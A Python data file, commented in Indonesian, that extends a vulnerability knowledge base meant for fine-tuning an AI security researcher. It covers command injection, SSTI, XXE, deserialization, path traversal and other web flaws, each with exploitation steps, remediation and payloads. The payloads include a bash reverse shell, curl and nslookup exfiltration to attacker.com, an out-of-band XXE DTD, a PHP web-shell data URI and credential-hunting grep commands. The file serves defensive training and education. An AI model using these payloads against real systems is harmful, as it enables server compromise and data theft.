# Knowledge base tambahan buat kelas vuln kritis yang belum ada / masih tipis
# di VULN_KNOWLEDGE (_create_training_data.py). Format-nya sengaja dibikin
# persis sama biar gampang di-merge pas bikin data fine-tune.
# Konten knowledge sengaja ditulis dalam bahasa Inggris karena dataset-nya Inggris.
# Ini murni buat riset keamanan / edukasi (fine-tune AI security researcher).

EXTRA_KNOWLEDGE = {
    "command_injection": {
        "name": "OS Command Injection",
        "impact": "Allows attackers to execute arbitrary operating system commands on the host running the application, leading to full server compromise, data theft, lateral movement into the internal network, deployment of reverse shells and malware, and complete takeover of the underlying infrastructure.",
        "types": ["In-band command injection", "Blind command injection (time-based)", "Out-of-band command injection (DNS/HTTP exfiltration)", "Argument injection"],
        "exploitation": [
            "Identify parameters that may be passed to shell commands: ping/host tools, file converters, archive utilities, backup functions, filename fields",
            "Inject shell metacharacters (;, |, &, &&, ||, `, $(), newline) to chain an attacker-controlled command onto the legitimate one",
            "Confirm execution with a harmless command whose output is reflected (id, whoami, hostname)",
            "For blind cases use time delays (sleep, ping -c 10) or out-of-band channels (nslookup/curl to attacker server) to detect execution",
            "Bypass filters using concatenation, IFS variable, quotes, wildcards, base64-encoded payloads piped to a decoder, or alternate separators",
            "Escalate from single-command execution to an interactive reverse shell for persistent access"
        ],
        "payloads": [
            "127.0.0.1; id",
            "127.0.0.1 && cat /etc/passwd",
            "| whoami",
            "`sleep 10`",
            "$(curl http://attacker.com/$(whoami))",
            "127.0.0.1 | nslookup $(id | base64).attacker.com",
            "; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "a${IFS}&&${IFS}cat${IFS}/etc/passwd"
        ],
        "remediation": "Avoid calling the OS shell entirely; use language-native APIs instead of shelling out. If a system call is unavoidable, pass arguments as an array/exec form (never a shell string) so no shell interpretation occurs. Apply strict allowlist validation of input, reject shell metacharacters, run the process with least privilege in a sandbox/container, and use parameterized library functions rather than string concatenation."
    },
    "ssti": {
        "name": "Server-Side Template Injection (SSTI)",
        "impact": "Allows attackers to inject template directives that are evaluated server-side, enabling arbitrary code execution, reading of sensitive files and environment variables, access to application internals and secrets, and ultimately full remote code execution and server takeover.",
        "types": ["Jinja2/Flask SSTI", "Twig SSTI", "Freemarker/Velocity (Java) SSTI", "Handlebars/Pug (Node.js) SSTI", "ERB (Ruby) SSTI"],
        "exploitation": [
            "Identify user input reflected into server-side templates: email/name fields, error messages, custom themes, report generators",
            "Detect the engine by submitting a mathematical probe such as {{7*7}} or ${7*7} and checking whether 49 is returned",
            "Fingerprint the specific engine using polyglot probes (e.g. {{7*'7'}} returns 7777777 in Jinja2 but 49 in Twig)",
            "Walk the object graph to reach dangerous callables (subclasses, builtins, os module, runtime exec)",
            "Read local files and environment variables to harvest secrets and configuration",
            "Chain the primitive into full OS command execution for a reverse shell"
        ],
        "payloads": [
            "{{7*7}}",
            "${7*7}",
            "{{7*'7'}}",
            "{{config.items()}}",
            "{{''.__class__.__mro__[1].__subclasses__()}}",
            "{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()}}",
            "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
            "<%= system('id') %>"
        ],
        "remediation": "Never pass user input into a template as part of the template source; pass it only as rendered data/variables through the engine's safe context. Use logic-less or sandboxed template engines, enable the engine's sandbox mode, and strictly validate any user-controllable template content. Keep business logic out of templates and run the renderer with least privilege."
    },
    "xxe": {
        "name": "XML External Entity (XXE) Injection",
        "impact": "Allows attackers to abuse XML parsers that resolve external entities to read arbitrary local files, perform server-side request forgery against internal services, exfiltrate data out-of-band, cause denial of service (billion laughs), and in some stacks achieve remote code execution.",
        "types": ["In-band/classic XXE (file disclosure)", "Blind/out-of-band XXE (OOB exfiltration)", "Error-based XXE", "XXE-based SSRF", "Billion Laughs (entity expansion DoS)"],
        "exploitation": [
            "Locate endpoints that accept XML: SOAP APIs, SAML, file uploads (DOCX/SVG/XML), REST endpoints honoring application/xml",
            "Inject a DOCTYPE with a custom external entity referencing a local file and reference it in an element value",
            "Read sensitive files such as /etc/passwd or application config to confirm the vulnerability",
            "For blind cases, host a malicious external DTD and use parameter entities to exfiltrate file contents over HTTP/FTP (OOB)",
            "Pivot to SSRF by pointing the entity at internal URLs or cloud metadata endpoints",
            "Trigger entity-expansion DoS when exfiltration paths are blocked"
        ],
        "payloads": [
            "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
            "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///c:/windows/win.ini\">]>",
            "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/meta-data/\">]>",
            "<!DOCTYPE foo [<!ENTITY % ext SYSTEM \"http://attacker.com/evil.dtd\"> %ext;]>",
            "<!ENTITY % file SYSTEM \"php://filter/convert.base64-encode/resource=/etc/passwd\">",
            "<!DOCTYPE lolz [<!ENTITY lol \"lol\"><!ENTITY lol2 \"&lol;&lol;&lol;&lol;\">]><lolz>&lol2;</lolz>",
            "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"expect://id\">]><foo>&xxe;</foo>"
        ],
        "remediation": "Disable DOCTYPE declarations and external entity/DTD processing in the XML parser (set FEATURE_SECURE_PROCESSING, disallow-doctype-decl, and disable external-general/parameter-entities). Prefer less complex data formats such as JSON when possible. Patch and configure XML libraries securely, validate and sanitize uploaded XML, and run parsers with least privilege and network egress restrictions."
    },
    "insecure_deserialization": {
        "name": "Insecure Deserialization",
        "impact": "Allows attackers to supply crafted serialized objects that, when deserialized, trigger gadget chains leading to remote code execution, authentication bypass, privilege escalation, denial of service, and tampering with application logic and stored data.",
        "types": ["Java (ObjectInputStream) deserialization", "PHP object injection (unserialize)", "Python pickle deserialization", "Ruby/Marshal deserialization", ".NET BinaryFormatter/Json.NET deserialization"],
        "exploitation": [
            "Identify serialized data in cookies, hidden fields, API bodies, caches, or message queues (Base64 blobs, magic bytes like rO0 for Java or O: for PHP)",
            "Determine the language/framework and available libraries on the classpath to pick viable gadget chains",
            "Use tooling (ysoserial for Java, phpggc for PHP) to generate a malicious serialized payload carrying a gadget chain",
            "Tamper with object properties to bypass authentication or escalate privileges (e.g. flip isAdmin)",
            "Deliver the payload to the deserialization sink and trigger execution",
            "Chain into OS command execution or a reverse shell, or cause resource-exhaustion DoS"
        ],
        "payloads": [
            "rO0ABXNyAC4...(Base64 Java serialized ysoserial CommonsCollections gadget)",
            "O:8:\"Evil\":1:{s:3:\"cmd\";s:2:\"id\";}",
            "cos\\nsystem\\n(S'id'\\ntR. (Python pickle __reduce__ payload)",
            "a:2:{i:0;O:4:\"User\":1:{s:7:\"isAdmin\";b:1;}i:1;s:4:\"data\";}",
            "{\"$type\":\"System.Windows.Data.ObjectDataProvider, ...\",\"MethodName\":\"Start\"}",
            "java -jar ysoserial.jar CommonsCollections5 'id' | base64",
            "TypeConfuseDelegate gadget chain targeting BinaryFormatter.Deserialize"
        ],
        "remediation": "Never deserialize untrusted data with native/unsafe deserializers. Use data-only formats (JSON/Protobuf) with strict schema validation and avoid polymorphic type handling. If native serialization is required, enforce allowlists of accepted classes/types, add integrity checks (signed/HMAC payloads), run with least privilege, and keep deserialization libraries patched."
    },
    "path_traversal": {
        "name": "Path Traversal / Local File Inclusion (LFI)",
        "impact": "Allows attackers to break out of the intended directory and read, include, or write arbitrary files on the server, exposing source code, credentials, configuration and system files, and in combination with log poisoning or PHP wrappers escalating to remote code execution.",
        "types": ["Relative path traversal (../)", "Absolute path injection", "Local File Inclusion (LFI)", "LFI to RCE (log poisoning, PHP filters/wrappers)", "Null-byte / extension-bypass traversal"],
        "exploitation": [
            "Find parameters referencing files or paths: file=, page=, template=, download=, path=, lang=, include=",
            "Inject traversal sequences (../) to climb directories toward sensitive targets like /etc/passwd or web.config",
            "Bypass filters with encoding (%2e%2e%2f), double encoding, nested sequences (....//), or absolute paths",
            "Use PHP wrappers (php://filter) to read source code as Base64 or (data://, expect://) to achieve code execution",
            "Poison a controllable log file (User-Agent) then include it via LFI to execute injected code",
            "Read application secrets and config to pivot to deeper compromise"
        ],
        "payloads": [
            "../../../../etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "....//....//....//etc/passwd",
            "/var/www/../../etc/passwd",
            "..\\..\\..\\windows\\win.ini",
            "php://filter/convert.base64-encode/resource=index.php",
            "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
            "../../../../var/log/apache2/access.log%00"
        ],
        "remediation": "Avoid passing user input into filesystem paths. Resolve the canonical path and verify it stays within an allowlisted base directory. Use an indirect mapping (IDs to server-side filenames) instead of raw paths, reject traversal sequences and encoded variants, disable dangerous stream wrappers, and run with least-privilege filesystem permissions."
    },
    "host_header_spoof": {
        "name": "Host Header Injection / Spoofing",
        "impact": "Allows attackers to control the Host header the application trusts, leading to web cache poisoning, password-reset poisoning (account takeover via attacker-controlled reset links), routing-based SSRF, open redirects, and bypass of host-based access controls.",
        "types": ["Password-reset poisoning", "Web cache poisoning via Host", "Host-based authentication bypass", "Routing-based SSRF", "X-Forwarded-Host override"],
        "exploitation": [
            "Submit requests with a modified Host header and observe whether it is reflected in links, redirects, or emails",
            "Test alternate headers the app may trust: X-Forwarded-Host, X-Host, X-Forwarded-Server, and duplicate Host headers",
            "Trigger a password reset and set Host to an attacker domain so the reset link points to the attacker's server",
            "Capture the leaked reset token when the victim clicks the poisoned link, then take over the account",
            "Poison shared caches by injecting an attacker Host that influences cached responses served to other users",
            "Abuse trusted routing to reach internal hosts (routing-based SSRF)"
        ],
        "payloads": [
            "Host: attacker.com",
            "X-Forwarded-Host: attacker.com",
            "Host: target.com\\r\\nX-Forwarded-Host: attacker.com",
            "Host: target.com:@attacker.com",
            "Host: attacker.com\\r\\n\\r\\n (duplicate Host header)",
            "X-Host: evil.com",
            "Host: localhost (host-based auth bypass attempt)"
        ],
        "remediation": "Do not trust the Host or X-Forwarded-* headers for generating absolute URLs, links, or security decisions. Use a server-side configured canonical domain (allowlist of valid hosts) and reject requests with unexpected Host values. Build password-reset and email links from a trusted configuration value, and validate the Host at the web server/load balancer."
    },
    "mass_assignment": {
        "name": "Mass Assignment / Auto-Binding",
        "impact": "Allows attackers to set object properties they should not control by adding extra fields to a request that the framework auto-binds to internal models, enabling privilege escalation (isAdmin=true), price/balance tampering, workflow bypass, and unauthorized modification of protected attributes.",
        "types": ["Privilege escalation via role field", "Price/balance tampering", "Account status/approval bypass", "Nested object/relationship injection", "Hidden field override"],
        "exploitation": [
            "Enumerate the object model from API responses to discover sensitive fields (role, isAdmin, verified, balance, user_id)",
            "Capture a legitimate create/update request and append the extra sensitive parameters",
            "Send the modified request and verify the protected field was changed server-side",
            "Try different content types and formats (JSON, form-encoded, nested arrays) if the first attempt is filtered",
            "Target nested or related objects the framework binds automatically (e.g. user[role])",
            "Confirm impact by escalating privileges, altering prices, or self-approving an account"
        ],
        "payloads": [
            "{\"username\":\"bob\",\"email\":\"bob@x.com\",\"isAdmin\":true}",
            "{\"product_id\":55,\"quantity\":1,\"price\":0.01}",
            "{\"name\":\"bob\",\"role\":\"administrator\",\"verified\":true}",
            "username=bob&balance=1000000",
            "{\"user\":{\"id\":1,\"account_status\":\"approved\"}}",
            "user[role]=admin",
            "{\"email\":\"x@x.com\",\"groups\":[\"admin\"]}"
        ],
        "remediation": "Explicitly allowlist which fields can be bound from user input (DTOs, strong parameters, field-level binding config). Never bind request data directly to persistence models. Keep sensitive attributes read-only or set them exclusively server-side, and enforce authorization checks on any attribute change regardless of how it was submitted."
    },
    "hardcoded_credentials": {
        "name": "Hardcoded / Exposed Credentials",
        "impact": "Secrets embedded in source code, client-side bundles, or configuration give attackers direct authenticated access to databases, cloud accounts, APIs, and third-party services, enabling data breaches, full account/infrastructure takeover, and lateral movement, often with the credentials being reusable across environments.",
        "types": ["Hardcoded API keys/tokens", "Hardcoded database credentials", "Secrets in client-side JavaScript", "Secrets in version control history", "Default/shared credentials"],
        "exploitation": [
            "Harvest client-side bundles, JS source maps, and inline scripts for tokens, API keys, and endpoints",
            "Search exposed repositories and git history for committed secrets (.env, config, key files)",
            "Scan response headers, HTML comments, and backup/config files left on the server",
            "Use automated secret scanners (regex for AWS keys, JWTs, private keys) across discovered assets",
            "Validate found credentials against the corresponding service to confirm they are live",
            "Leverage valid secrets to access data stores, cloud consoles, or APIs and pivot further"
        ],
        "payloads": [
            "grep -rniE '(api_key|apikey|secret|password|token)\\s*[=:]' .",
            "AKIA[0-9A-Z]{16} (AWS access key id pattern)",
            "GET /static/js/main.bundle.js (inspect for embedded keys)",
            "git log -p | grep -iE 'password|secret|api[_-]?key'",
            "-----BEGIN RSA PRIVATE KEY----- (leaked private key)",
            "GET /.env",
            "eyJhbGciOiJ (hardcoded JWT in frontend code)"
        ],
        "remediation": "Never commit secrets to code or ship them to the client. Store credentials in a secrets manager or environment configuration injected at runtime, rotate any exposed secret immediately, and scrub it from version-control history. Add pre-commit secret scanning and CI checks, enforce least-privilege scopes on keys, and separate secrets per environment."
    },
    "unauthenticated_access": {
        "name": "Missing Authentication / Unauthenticated Access",
        "impact": "Sensitive functionality or data is reachable without any authentication, allowing anyone to access admin panels, internal APIs, databases, and management interfaces, resulting in full data exposure, unauthorized administrative actions, and complete system compromise.",
        "types": ["Unprotected admin/management interfaces", "Unauthenticated API endpoints", "Exposed debug/actuator/metrics endpoints", "Open databases and dashboards", "Forced-browsing to protected pages"],
        "exploitation": [
            "Enumerate hidden or sensitive paths via wordlists, sitemaps, JS references, and robots.txt",
            "Directly request admin, internal, and API endpoints without providing credentials",
            "Check for exposed framework management/debug endpoints (actuator, metrics, debug consoles)",
            "Probe common data stores and dashboards left open to the internet",
            "Force-browse to post-authentication pages to see if server-side access control is missing",
            "Perform sensitive state-changing actions to confirm the lack of authentication"
        ],
        "payloads": [
            "GET /admin",
            "GET /api/v1/users (no Authorization header)",
            "GET /actuator/env",
            "GET /.git/config",
            "GET /phpmyadmin/",
            "GET /swagger-ui.html (then invoke endpoints unauthenticated)",
            "GET /internal/admin/dashboard"
        ],
        "remediation": "Enforce authentication and authorization on every non-public endpoint by default (deny-by-default). Protect admin/management and debug interfaces, disable or lock down framework actuator/debug endpoints in production, require network restrictions for internal services, and verify access control server-side on every request rather than hiding links."
    }
}

# Mapping severity tiap kelas. Tingkat keparahan dipilih sesuai dampak RCE/takeover
# (CRITICAL) vs akses/kebocoran serius tapi butuh chaining (HIGH).
EXTRA_SEVERITY = {
    "command_injection": "CRITICAL",
    "ssti": "CRITICAL",
    "xxe": "CRITICAL",
    "insecure_deserialization": "CRITICAL",
    "unauthenticated_access": "CRITICAL",
    "path_traversal": "HIGH",
    "host_header_spoof": "HIGH",
    "mass_assignment": "HIGH",
    "hardcoded_credentials": "HIGH",
}
